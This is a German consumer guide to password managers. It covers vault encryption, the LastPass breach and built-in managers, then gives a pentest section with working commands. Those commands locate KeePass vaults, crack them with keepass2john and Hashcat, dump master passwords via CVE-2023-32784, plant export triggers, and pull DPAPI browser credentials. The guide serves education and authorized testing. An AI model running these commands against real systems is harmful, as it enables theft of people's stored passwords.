---
title: "Passwort-Manager: So funktioniert er und ob er sicher ist"
description: "Passwort-Manager erklärt: was er speichert, wie er funktioniert und ob er sicher ist. Dazu echte Angriffe, von KeePass bis Chrome, und wie du heute startest."
image: /password-manager.webp
draft: false
date: 2027-01-01
categories:
  - guides-resources
subcategories:
  - concetti
tags: []
slug: passwort-manager
keyword: passwort manager
ai_label: translated
---
Ein **Passwort-Manager** ist ein Programm, das alle deine Passwörter in einem verschlüsselten Tresor aufbewahrt, neue erstellt und sie für dich in die Seiten einträgt. Du merkst dir nur ein einziges Passwort, das Hauptpasswort, und jedes Konto bekommt ein langes, eigenes. Für fast alle ist das sicher, und es ist deutlich besser, als überall dasselbe Passwort zu nehmen. Allerdings hat er eine klare Schwachstelle: Wer den geöffneten Tresor in die Hände bekommt, bekommt alles. Hier erfährst du, wie er funktioniert, wie du den richtigen auswählst und wo der von Google steckt. Dazu kommt der Teil, der meist fehlt: wie er in einem Penetrationstest (einem simulierten, autorisierten Angriff) angegriffen wird und was das für dich ändert.

## Wie funktioniert ein Passwort-Manager?

Stell dir einen Safe vor, in dem für jede Seite ein Zettel liegt: Adresse, Benutzername, Passwort. Der Safe heißt *Vault* (Tresor) und ist eine verschlüsselte Datei. Geöffnet wird er nur mit dem **Hauptpasswort**, auch *Master-Passwort* genannt.

Das Hauptpasswort wird nicht einfach so benutzt. Eine absichtlich langsame Funktion, KDF (Schlüsselableitungsfunktion) genannt, macht daraus den Schlüssel, der den Tresor öffnet. Für dich dauert das einen Augenblick. Wer Millionen Passwörter durchprobiert, muss diesen Augenblick bei jedem einzelnen Versuch wiederholen.

![Was passiert, wenn du eine Seite öffnest](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDU1OCIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtEdSB8IFBhc3N3b3J0LU1hbmFnZXIgfCBTZWl0ZSZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBIYXVwdHBhc3N3b3J0IG9kZXIgRmluZ2VyYWJkcnVjayZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCBHZcO2ZmZuZXRlciBUcmVzb3IgYXVmIGRlaW5lbSBHZXLDpHQmcXVvdDssICZxdW90OzEgJmd0OyAzIHwgRHUgw7ZmZm5lc3QgZGllIEFubWVsZGVzZWl0ZSZxdW90OywgJnF1b3Q7MiAmZ3Q7IDMgfCBHbGVpY2hlIEFkcmVzc2U6IGbDvGxsdCBkYXMgUGFzc3dvcnQgYXVzJnF1b3Q7LCAmcXVvdDshIDMgJmd0OyAyIHwgQW5kZXJlIEFkcmVzc2U6IGtlaW4gVm9yc2NobGFnJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjU1OCIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iNzUiIHgyPSIxMDEuMzMzIiB5Mj0iNTQ2IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjI4MCIgeTE9Ijc1IiB4Mj0iMjgwIiB5Mj0iNTQ2IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjQ1OC42NjciIHkxPSI3NSIgeDI9IjQ1OC42NjciIHkyPSI1NDYiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8cmVjdCB4PSI3My41MDcxIiB5PSI4OSIgd2lkdGg9IjIzNC4zMTkiIGhlaWdodD0iNTgiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iMTExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4xLiBIYXVwdHBhc3N3b3J0IG9kZXI8L3RleHQ+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iMTM0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj5GaW5nZXJhYmRydWNrPC90ZXh0PgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMTYxIiB4Mj0iMjc2IiB5Mj0iMTYxIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSI2Ni4xODgzIiB5PSIxODUiIHdpZHRoPSIyNDguOTU3IiBoZWlnaHQ9IjU4IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjIwNyIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4gR2XDtmZmbmV0ZXIgVHJlc29yIGF1ZjwvdGV4dD4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIyMzAiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPmRlaW5lbSBHZXLDpHQ8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjI1NyIgeDI9IjEwNS4zMzMiIHkyPSIyNTciIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjEzMC4yOTEiIHk9IjI4MSIgd2lkdGg9IjI5OS40MTgiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIzMDMiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjMuIER1IMO2ZmZuZXN0IGRpZSBBbm1lbGRlc2VpdGU8L3RleHQ+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSIzMzAiIHgyPSI0NTQuNjY3IiB5Mj0iMzMwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyMjcuOTA2IiB5PSIzNTQiIHdpZHRoPSIyODIuODU0IiBoZWlnaHQ9IjU4IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjM2OS4zMzMiIHk9IjM3NiIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NC4gR2xlaWNoZSBBZHJlc3NlOiBmw7xsbHQgZGFzPC90ZXh0PgogIDx0ZXh0IHg9IjM2OS4zMzMiIHk9IjM5OSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+UGFzc3dvcnQgYXVzPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSI0MjYiIHgyPSI0NTQuNjY3IiB5Mj0iNDI2IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyNDUuMjQiIHk9IjQ1MCIgd2lkdGg9IjI0OC4xODYiIGhlaWdodD0iNTgiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMzY5LjMzMyIgeT0iNDcyIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj41LiBBbmRlcmUgQWRyZXNzZToga2VpbjwvdGV4dD4KICA8dGV4dCB4PSIzNjkuMzMzIiB5PSI0OTUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPlZvcnNjaGxhZzwvdGV4dD4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9IjUyMiIgeDI9IjI4NCIgeTI9IjUyMiIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3dSZWQpIi8+CiAgPHJlY3QgeD0iMjAiIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMTAxLjMzMyIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+RHU8L3RleHQ+CiAgPHJlY3QgeD0iMTk4LjY2NyIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPlBhc3N3b3J0LU1hbmFnZXI8L3RleHQ+CiAgPHJlY3QgeD0iMzc3LjMzMyIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSI0NTguNjY3IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj5TZWl0ZTwvdGV4dD4KPC9zdmc+Cg==)

Der letzte Schritt ist genauso wichtig wie die Verschlüsselung. Das Programm vergleicht die echte Adresse der Seite mit der gespeicherten. Wenn du auf einer gut gemachten Kopie gelandet bist, kannst du darauf hereinfallen, er schlägt dort aber meist nichts vor. Dieses Schweigen ist ein Warnsignal: Kopier das Passwort dann nicht von Hand.

Außer Passwörtern kann er auch [Passkeys](/de/artikel/passkey/) speichern (Zugangsschlüssel, die das Passwort ersetzen), dazu Karten, Notizen und Bestätigungscodes.

## Ist ein Passwort-Manager sicher?

Ja, für die meisten Menschen. Das britische National Cyber Security Centre (NCSC) empfiehlt sie und gibt die Schwächen offen zu: Sie sind ein attraktives Ziel, wurden in der Vergangenheit erfolgreich angegriffen, und das wird wieder passieren.

Der richtige Vergleich ist nicht Perfektion, sondern das, was du heute tust:

| Situation | Ohne Passwort-Manager | Mit Passwort-Manager |
| --- | --- | --- |
| Ein Dienst, bei dem du angemeldet bist, wird gehackt | Hast du das Passwort wiederverwendet, probieren sie die gleiche Kombination überall | Du änderst nur ein Passwort |
| Du landest auf einer gefälschten Anmeldeseite | Du entscheidest nach Gefühl | Er schlägt das Passwort nicht vor, weil die Adresse anders ist |
| Ein Schadprogramm läuft auf deinem Computer | Es klaut, was du tippst und was der Browser speichert | Es kann alles stehlen, wenn der Tresor offen ist |
| Du vergisst das Passwort | Du setzt es Seite für Seite zurück | Ist es das Hauptpasswort, riskierst du, den Tresor zu verlieren |

Die erste Zeile ist der Grund, ihn zu benutzen. Gestohlene Passwörter auf anderen Seiten auszuprobieren heißt Credential Stuffing und gehört zu den billigsten Angriffen überhaupt. Um zu sehen, ob deine schon irgendwo im Umlauf sind, gibt es [Have I Been Pwned](/de/artikel/have-i-been-pwned/).

Die dritte Zeile ist die echte Grenze. Kein Passwort-Manager rettet dich auf einem Computer, der schon infiziert ist.

### Der Diebstahl der LastPass-Tresore 2022

Das solltest du kennen, bevor du dich entscheidest. Am 25. August 2022 meldete LastPass einen Einbruch in die Entwicklungsumgebung. Am 30. November folgte die zweite, deutlich schwerere Meldung: Die Angreifer hatten verschlüsselte Kopien der Tresore einiger Kunden und weitere persönliche Daten erbeutet.

Ein gestohlener verschlüsselter Tresor öffnet sich nicht von allein, aber man kann ihn **ohne Versuchsbegrenzung und ohne dass es jemand bemerkt** angreifen. Laut Forschern, die KrebsOnSecurity zitiert, hatten viele Opfer der späteren Krypto-Diebstähle drei Dinge gemeinsam:

- ein schwaches Hauptpasswort;
- ein altes Konto, das mit weniger Iterationen geschützt war (den Durchläufen der langsamen Funktion);
- die Wiederherstellungsphrase des Wallets, in den Notizen gespeichert.

Im März 2025 schrieben US-Bundesermittler in einem Gerichtsdokument, dass sie bei einem Diebstahl über 150 Millionen Dollar zum selben Schluss gekommen seien. LastPass antwortete, es habe keine endgültigen Beweise für diesen Zusammenhang.

Die Lehre gilt für jedes Produkt: Der Tresor kann abfließen, deshalb **muss das Hauptpasswort für sich allein halten**.

### Was, wenn ich das Hauptpasswort vergesse?

Das hängt vom Produkt ab. Wo nur du den Schlüssel hast, kann der Support dir den Tresor nicht wieder öffnen. Suche vor dem Befüllen nach dem Punkt „Wiederherstellung“ und richte vorab ein, was angeboten wird: Wiederherstellungscode, Notfallkontakt, ausgedruckter Zettel. Bewahre ihn verschlossen auf, weit weg vom Computer.

## Google Passwort-Manager öffnen: Was er ist und wo er steckt

Den Google Passwort-Manager öffnest du, ohne etwas zu installieren: Er steckt schon in Chrome und Android. Wenn Chrome dich gefragt hat „Passwort speichern?“ und du Ja gesagt hast, benutzt du ihn bereits.

| Wo du bist | So öffnest du ihn |
| --- | --- |
| In jedem Browser | Geh auf `passwords.google.com` und melde dich an |
| Chrome auf dem Computer | Gib `chrome://password-manager/settings` in die Adresszeile ein |
| Chrome auf dem Computer, über das Menü | Mehr, dann **Passwörter und automatisches Ausfüllen**, dann **Google Passwort-Manager** |
| Android | Einstellungen, Google, dann der Eintrag für den Passwort-Manager. Der Weg ist je nach Hersteller anders |

Von dort siehst du die gespeicherten Passwörter, änderst sie, exportierst sie und startest die **Passwortcheck**, die Passwörter meldet, die in einem Datenleck aufgetaucht sind.

### Ist der Passwort-Manager von Google sicher?

Die Passwörter sind unterwegs und auf den Servern verschlüsselt. Im normalen Modus liegt der Schlüssel aber in deinem Google-Konto: Google nutzt ihn, wenn du die Passwörter brauchst. Wer in dein Konto kommt, kann an alles gelangen.

Zwei Einstellungen machen den Unterschied:

1. **Bestätigung in zwei Schritten** für das Google-Konto, besser mit einem Passkey oder einem Hardware-Schlüssel.
2. **Verschlüsselung auf dem Gerät** (on-device) in den Einstellungen des Passwort-Managers. Den Schlüssel hältst dann du, und Google kann die Passwörter nicht lesen. Achtung: Ist sie einmal aktiviert, [lässt sie sich nicht rückgängig machen](https://support.google.com/accounts/answer/11350823?hl=de), und wenn du den Schlüssel verlierst, kannst du auch die Passwörter verlieren.

### Wofür die PIN des Google Passwort-Managers da ist

Chrome lässt sie anlegen, wenn du den ersten Passkey auf einem Computer oder einem iPhone speicherst. Sie dient dazu, Passkeys auf einem neuen Gerät zu nutzen und zu beweisen, dass du es bist. Es ist weder die SIM-PIN noch dein Google-Passwort.

Hast du sie vergessen, öffne Chrome auf einem Gerät, auf dem du den Manager schon benutzt hast, geh in seine Einstellungen und wähle **PIN des Google Passwort-Managers ändern**. Die alte kann dir niemand verraten. Bekommst du die PIN von keinem Gerät mehr zurück, bleibt nur, die Passkeys zu löschen und sie danach Seite für Seite neu anzulegen.

## Passwort-Manager für iPhone, Android und Windows

Für iPhone, Android und Windows hat jedes System schon einen Passwort-Manager an Bord, und für den Anfang reicht das, solange das Handy eine ordentliche Displaysperre hat.

- **iPhone, iPad und Mac**: Ab iOS 18 und macOS Sequoia gibt es die App **Passwörter**. Sie speichert Passwörter, Passkeys, WLAN-Zugänge und Bestätigungscodes und synchronisiert sie über den iCloud-Schlüsselbund zwischen deinen Geräten. Am PC erreichst du sie mit iCloud für Windows.
- **Android**: Dort gibt es den Passwort-Manager von Google. Auf Galaxy-Handys findest du außerdem den **Samsung Passwort-Manager** (Samsung Pass), der sich mit biometrischen Daten entsperrt.
- **Windows**: Der Microsoft Password Manager steckt in Edge und nutzt dein Microsoft-Konto.

Wenn du ein iPhone und einen Windows-PC hast oder verschiedene Browser nutzt, lohnt sich ein eigenes Programm, das überall läuft.

## Welcher ist der beste Passwort-Manager für dich?

Das hängt von deinen Geräten ab, und drei Typen decken fast alles ab. Eine Rangliste veröffentlichen wir nicht: Wir haben nicht alle Produkte getestet, und eine Liste der „besten“ ohne Belege wäre Werbung.

| Typ | Beispiele | Passt, wenn | Schwachpunkt |
| --- | --- | --- | --- |
| Im Browser oder im System | Google, Apple, Microsoft | Du sofort starten willst und in einem einzigen Ökosystem bleibst | Alles hängt an diesem Konto |
| Eigenständig, mit Online-Tresor | Bitwarden, 1Password, Proton Pass, Keeper, NordPass | Du verschiedene Geräte nutzt oder mit Familie und Kollegen teilst | Der Tresor liegt auf Servern einer Firma, die gehackt werden kann |
| Datei auf deinem Gerät | KeePassXC, KeePass | Du die volle Kontrolle willst | Kopien und Synchronisation machst du selbst |

Dann stell dem Hersteller diese Fragen. Findest du eine Antwort nicht, ist das schon eine Information:

1. Wird auf meinem Gerät verschlüsselt, sodass die Firma den Tresor **nicht** lesen kann?
2. Sind auch Seitenadressen und Notizen verschlüsselt oder nur die Passwörter?
3. Welche KDF nutzt er, mit welchen Werten? **Argon2id** oder PBKDF2 mit Hunderttausenden Iterationen sind gute Antworten. Werden alte Konten aktualisiert?
4. Gibt es die Bestätigung in zwei Schritten mit Passkey oder Hardware-Schlüssel?
5. Gibt es veröffentlichte externe Sicherheitsprüfungen im Volltext?
6. Kann ich alles exportieren und wieder gehen?
7. Wie hat er den letzten Vorfall beschrieben? Daten und Details sagen mehr als das Wort „sicher“ auf dem Logo.

Dieselben Fragen gelten für Norton, Kaspersky, Avira und Bitdefender. Dass er im Virenschutz enthalten ist, ist bequem, aber kein Sicherheitsnachweis.

### Welche Passwort-Manager gibt es kostenlos?

Kostenlos heißt nicht schlechter: **KeePassXC** und **KeePass** sind gratis und quelloffen. Die Passwort-Manager von Google, Apple und Microsoft verlangen kein Abo. Mehrere Online-Dienste, darunter **Bitwarden**, haben einen kostenlosen Tarif: Schau auf der Website nach, ob er die Zahl der Geräte begrenzt.

Lade immer von der Herstellerseite oder aus dem offiziellen Store herunter, und gib die Adresse selbst ein. Ein gefälschter Passwort-Manager ist der einfachste Weg, dir alle Passwörter auf einen Schlag abzunehmen.

### Welche Passwort-Manager sind zu empfehlen?

Das BSI, das deutsche Bundesamt für Sicherheit in der Informationstechnik, nennt keinen bestimmten Passwort-Manager. Es sagt aber, dass sich ein Passwort-Manager [in der Regel lohnt](https://www.bsi.bund.de/DE/Themen/Verbraucherinnen-und-Verbraucher/Informationen-und-Empfehlungen/Cyber-Sicherheitsempfehlungen/Accountschutz/Sichere-Passwoerter-erstellen/Passwort-Manager/passwort-manager_node.html), und gibt dir vor der Wahl ein paar Fragen mit auf den Weg:

- Für welche Konten brauchst du ihn?
- Lieber im Browser oder in einem eigenen Programm?
- Liegen die Daten in der Cloud oder auf deiner Festplatte?
- Brauchst du einen zweiten Faktor?
- Ist dein Hauptpasswort wirklich stark?

Beim Passwort-Manager des Browsers ist das BSI vorsichtig: Schadsoftware kann die Zugangsdaten ziemlich leicht auslesen. Bei einem Dienst in der Cloud rät es, auf den Standort der Server zu achten, denn davon hängt ab, welches Recht deine Daten schützt.

## Wie ein Passwort-Manager im Penetrationstest angegriffen wird

Die Verschlüsselung knackt man fast nie. Man sucht einen vergessenen Tresor, ein schwaches Hauptpasswort oder ein Programm, das schon offen ist. Alles Folgende machst du nur auf eigenen Systemen oder mit schriftlicher Genehmigung.

| Was ich in der Hand habe | Weg | Was ich bekomme |
| --- | --- | --- |
| Nur die Datei `.kdbx` | keepass2john, dann John oder Hashcat | Das Hauptpasswort, wenn es schwach ist |
| Ein Speicherabbild mit altem KeePass | CVE-2023-32784 | Das Hauptpasswort, bis auf das erste Zeichen |
| Schreibzugriff auf das Benutzerprofil | KeePass-Trigger vor 2.54 | Export im Klartext beim nächsten Öffnen |
| Eine Benutzersitzung unter Windows | Browser und DPAPI | Im Browser gespeicherte Passwörter und Cookies |
| Nur die E-Mail-Adresse | Phishing | Hauptpasswort und Sitzung |

Im MITRE ATT&CK-Katalog heißt das Technik **T1555.005**, die Browser-Variante ist T1555.003.

### KeePass-Tresore finden

KeePass ist in Firmen der typische Fall, weil der Tresor eine normale Datei ist: Er landet in Netzlaufwerken, Backups und Anhängen.

```bash
# Linux oder eine eingebundene Freigabe: Tresore und Schlüsseldateien
find /mnt/share -type f \( -iname '*.kdbx' -o -iname '*.kdb' -o -iname '*.keyx' -o -iname '*.key' \) 2>/dev/null
```

```powershell
# Windows: Tresore, Schlüsseldateien und Konfiguration in den Benutzerordnern
Get-ChildItem C:\Users -Recurse -Force -Include *.kdbx,*.kdb,*.keyx,KeePass.config.xml -ErrorAction SilentlyContinue |
  Select-Object FullName, LastWriteTime
```

Schau vor allem in `KeePass.config.xml` unter `AppData\Roaming\KeePass` nach: Dort stehen die zuletzt geöffneten Tresore und die zugehörige Schlüsseldatei. So findest du sie auch, wenn der Tresor auf einem Server liegt.

Mit einem Administratorkonto auf der Maschine macht NetExec dieselbe Suche aus der Ferne:

```bash
# Suche den Prozess KeePass.exe und die zugehörigen Dateien
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_discover
```

Ein kürzliches Änderungsdatum heißt: Tresor in Benutzung. Einer, der seit Jahren unberührt ist, kann Passwörter enthalten, die nie geändert wurden, also solltest du ihn trotzdem prüfen.

### KeePass-Datei mit keepass2john und Hashcat knacken

Der Tresor enthält alles, was man braucht, um ein Passwort zu prüfen. `keepass2john`, das in der Jumbo-Version von John the Ripper enthalten ist, extrahiert das in einer Zeile:

```bash
# Vom Tresor zur Zeile, die geknackt werden soll
keepass2john Vault.kdbx > vault.hash
# Hast du auch die Schlüsseldatei gefunden, füge sie hinzu
keepass2john -k secret.keyx Vault.kdbx > vault.hash
# Erster Versuch mit einer Wortliste
john --format=KeePass --wordlist=words.txt vault.hash
# Zeigt das Ergebnis
john --show vault.hash
```

Wir haben einen Testtresor mit KeePassXC und dem Passwort `autumn2024` angelegt. John hat es sofort gefunden:

```text
Loaded 1 password hash (KeePass [AES/Argon2 512/512 AVX512F])
Cost 1 (t (rounds)) is 1000000 for all loaded hashes
Cost 4 (KDF [0=Argon2d 2=Argon2id 3=AES]) is 3 for all loaded hashes
autumn2024       (Vault)
```

Entscheidend ist die Zeile `Cost 4`. Sie sagt dir, welche KDF den Tresor schützt, und davon hängt das Werkzeug ab:

| Zeilenbeginn | Format | Hashcat |
| --- | --- | --- |
| `$keepass$*2*` | KDBX 3, KDF auf AES-Basis | Typ 13400 |
| `$keepass$*4*` mit Argon2 | KDBX 4 | Typ 34300, in neueren Versionen |
| `$keepass$*4*` mit AES | KDBX 4 | Typ 34301, in neueren Versionen |

```bash
# KDBX 3 mit einer Liste; --username überspringt den Namen, den keepass2john einträgt
hashcat -m 13400 --username vault.hash words.txt
# Wort plus Jahr: probiert autumn2020, autumn2021 usw.
hashcat -m 13400 --username vault.hash -a 6 base.txt '202?d'
```

Der zweite Befehl hat `autumn2024` gefunden, ausgehend von einer Datei mit nur zwei Wörtern. Eine Jahreszeit plus ein Jahr ist kein gutes Hauptpasswort, auch wenn es zehn Zeichen hat. Listen, Regeln und Masken werden im [Hashcat-Leitfaden](/de/artikel/hashcat/) erklärt.

Was schiefgehen kann:

- **`Salt-value exception` in Hashcat**: Die Version 6.2.6 antwortet so auf einen KDBX-4-Tresor mit Argon2. Du brauchst eine neuere Version oder John, das bei uns den Tresor geöffnet hat.
- **Kein Ergebnis, obwohl das Passwort stimmt**: Der Tresor nutzt eine Schlüsseldatei. Ohne `-k` ist unser Test gescheitert, mit der Schlüsseldatei hat es geklappt.
- **`john` kennt das KeePass-Format nicht**: Du hast die Basisversion deiner Distribution, du brauchst die Jumbo-Version.

### Das Hauptpasswort mit CVE-2023-32784 aus dem Speicher lesen

KeePass 2 bis 2.53.1 hinterließ im Speicher für jedes Zeichen, das du ins Passwortfeld tippst, ein Textstück. Wer ein Abbild des Speichers hat, rekonstruiert das Hauptpasswort, bis auf das erste Zeichen. Das funktioniert auch bei gesperrtem Tresor und manchmal noch nach dem Schließen des Programms. Geeignet sind das Prozessabbild, `pagefile.sys`, `hiberfil.sys` oder der gesamte RAM.

```powershell
# Braucht .NET; das Prozessabbild lässt sich auch im Task-Manager erstellen
git clone https://github.com/vdohney/keepass-password-dumper
cd keepass-password-dumper
dotnet run C:\Lab\KeePass.DMP
```

Schau im Ergebnis auf die Zeichen, die für jede Position vorgeschlagen werden: Sind es mehrere, hat der Nutzer mehrere Passwörter getippt. Das erste Zeichen probierst du von Hand aus. Es funktioniert nicht, wenn das Passwort eingefügt wurde, und KeePassXC ist nicht betroffen, weil es ein anderes Programm ist. Der Fehler ist ab Version 2.54 behoben. Um ein RAM-Abbild zu erzeugen und auszuwerten, gibt es den Leitfaden zu Volatility 3.

### KeePass-Trigger missbrauchen

*Trigger* sind Automatismen: „Wenn ich den Tresor öffne, mach das“. Vor 2.54 lagen sie in der Konfiguration des Benutzers. Wer diese Datei schreiben konnte, hat einen Trigger eingefügt, der beim nächsten Öffnen alles im Klartext exportiert, ohne das Passwort zu kennen. Das ist der Fall CVE-2023-24055, den der Hersteller bestreitet: Für ihn hat, wer ohnehin in diesem Profil schreiben kann, sowieso gewonnen.

```bash
# Der Pfad kommt von keepass_discover; CHECK zeigt, ob schon ein bösartiger Trigger existiert
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=CHECK KEEPASS_CONFIG_PATH="$CONFIG"
# Fügt den Export-Trigger ein, nur wenn der Auftrag das vorsieht
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=ADD KEEPASS_CONFIG_PATH="$CONFIG"
# Entfernt den Trigger und löscht die exportierte Datei
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=CLEAN KEEPASS_CONFIG_PATH="$CONFIG"
```

Der Export ist eine `export.xml`-Datei mit allen Passwörtern der Firma im Klartext, meist in `C:\Users\Public`. Lass sie nicht eine Minute lang liegen: Vereinbare vorher, wo sie hinkommt, und beende es immer mit `CLEAN`.

Ab 2.54 gelten Trigger nur noch, wenn sie in der vom Administrator vorgegebenen Konfigurationsdatei stehen. Kann der Nutzer nicht in den Programmordner schreiben, ist dieser Weg zu.

### Im Browser gespeicherte Passwörter und DPAPI

Unter Windows schützen Chromium-basierte Browser Passwörter mit DPAPI, dem Windows-Dienst, der Geheimnisse mit dem Schlüssel des Benutzers verschlüsselt. Die Grenze steckt in seiner Logik: Ein Programm, das **unter diesem Benutzer** läuft, kann Windows bitten, sie zu entschlüsseln.

```bash
# Mit DPAPI geschützte Geheimnisse auf einem entfernten Rechner, inklusive Browser
nxc smb "$TARGET" -u "$USER" -p "$PASS" --dpapi
```

Dafür braucht man lokale Administratorrechte. Schau im Ergebnis zuerst nach Zugängen zu VPN, Mail und Admin-Oberflächen. Aus der Sitzung des Benutzers geht dieselbe Arbeit mit SharpDPAPI und dessen SharpChrome.

Ab Chrome 127 gibt es einen zusätzlichen Schutz, **App-Bound Encryption**: Ein Dienst mit Systemrechten prüft, welches Programm die Daten anfordert. Er begann bei den Cookies. Den Diebstahl macht er nicht unmöglich, zwingt Schadsoftware aber, hohe Rechte zu holen oder sich in Chrome einzuschleusen, und das fällt auf.

### Infostealer: der häufigste Diebstahl

